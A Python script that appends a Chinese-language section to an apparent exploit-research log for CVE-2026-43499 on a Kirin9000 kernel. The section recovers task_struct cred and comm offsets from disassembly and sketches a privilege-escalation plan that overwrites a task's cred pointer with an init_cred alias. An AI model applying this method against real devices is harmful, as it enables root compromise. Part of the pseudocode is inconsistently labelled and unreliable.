#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §79: true task_struct offsets recovered from the kernel image, and the
child_task verdict is real."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §79 第 79 轮：从内核镜像里把 `task_struct` 的真实偏移挖出来

### 79.1 方法：反汇编"必然碰这个字段"的函数

本机没有 `/sys/kernel/btf/`（BTF 没导出），但**镜像在手**，所以直接读指令：

```
_work/py/task_offsets.py <image_off> <size> [要过滤的助记符]
```

#### `comm` —— `__set_task_comm`（off `0x0204856ec`）

```asm
+0x002c  mov  x19, x0                 ; x19 = tsk
+0x0164  add  x22, x19, #0x810        ; x22 = &tsk->comm
+0x0174  bl   0xffffffc010b05f54       ; strscpy_pad(&tsk->comm, buf, len)
```

⇒ **`comm = 0x810`**。

#### `cred` —— `__arm64_sys_getuid`（off `0x0200f4354`）

```asm
+0x000c  ldr  x8, [x8, #0x800]        ; x8 = current->cred
+0x0010  ldr  x0, [x8, #0x88]         ; cred->user_ns
+0x0014  ldr  w1, [x8, #0x4]          ; cred->uid
```

⇒ **`cred = 0x800`**（与 `commit_creds` 的 `stlr x20,[x8]/[x9]` 一对一致），
`cred->uid = +0x4`、`cred->user_ns = +0x88`。

**结论：我们 profile 里的 `task_cred_off=0x800` / `task_comm_off=0x810` 都是对的**
（`task_comm_off()` 实测返回 `0x810`，此前记的 0x830 是错的）。

### 79.2 因此"`child_task` 不是 victim"这个判定是真的

上一轮那次三连崩之后补跑的 d1/d3 两次（校验写都 `success=1` 落地）：

```
L5 check: comm before=[ghostleaf_01234] after=[ghostleaf_01234] => child_task is NOT the victim
```

而这一轮确认了 `comm` 偏移没错（`0x810`）⇒ **结论成立**：
`perf_find_task()` 泄漏出来的 `child_task` 确实不是 victim 的 `task_struct`。
这也解释了为什么"cred 写落地、uid 不变"（写打在了别人的 task 上）。

### 79.3 下一步：把"走查"压到 **1 次读 + 1 次写**

现在有两条确定的事实：
* `init_task + 0x540`（`tasks.prev`）一跳就是最近的 fork；
* `task_struct` 都从同一个 slab 分配 ⇒ **同一次 boot 内高 32 位大概率相同**。

于是可以：

```
lo  = kread32(init_task + 0x540)                 # 1 次写
task = ((child_task & ~0xffffffffULL) | lo) - 0x538
写 *(task + 0x800) = init_cred 别名              # 1 次写
verify uid（免费，不走链）
   成功 → 写 pid0（1 次写），L5 完成
   失败 → 换高 32 位（child_task 的高位 ±1/±2）重来
```

这样一次尝试只要 **2 次写**（≈ 0.5² = 25%），验证还是免费的 uid 读数，
比"读 4 次再写 2 次"的现实得多。

### 79.4 本轮产物

| 文件 | 内容 |
|---|---|
| `_work/py/task_offsets.py` | 反汇编取偏移的小工具（本轮的核心产出） |
| `_work/py/patch_comm_off.py` / `_work/dev/task_check2.sh` | `GLK_COMM_OFF` 覆盖开关与对应跑法 |
| `_work/ce_e1.log`、`_work/ck_d1.log`、`_work/ck_d3.log` | 校验证据 |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
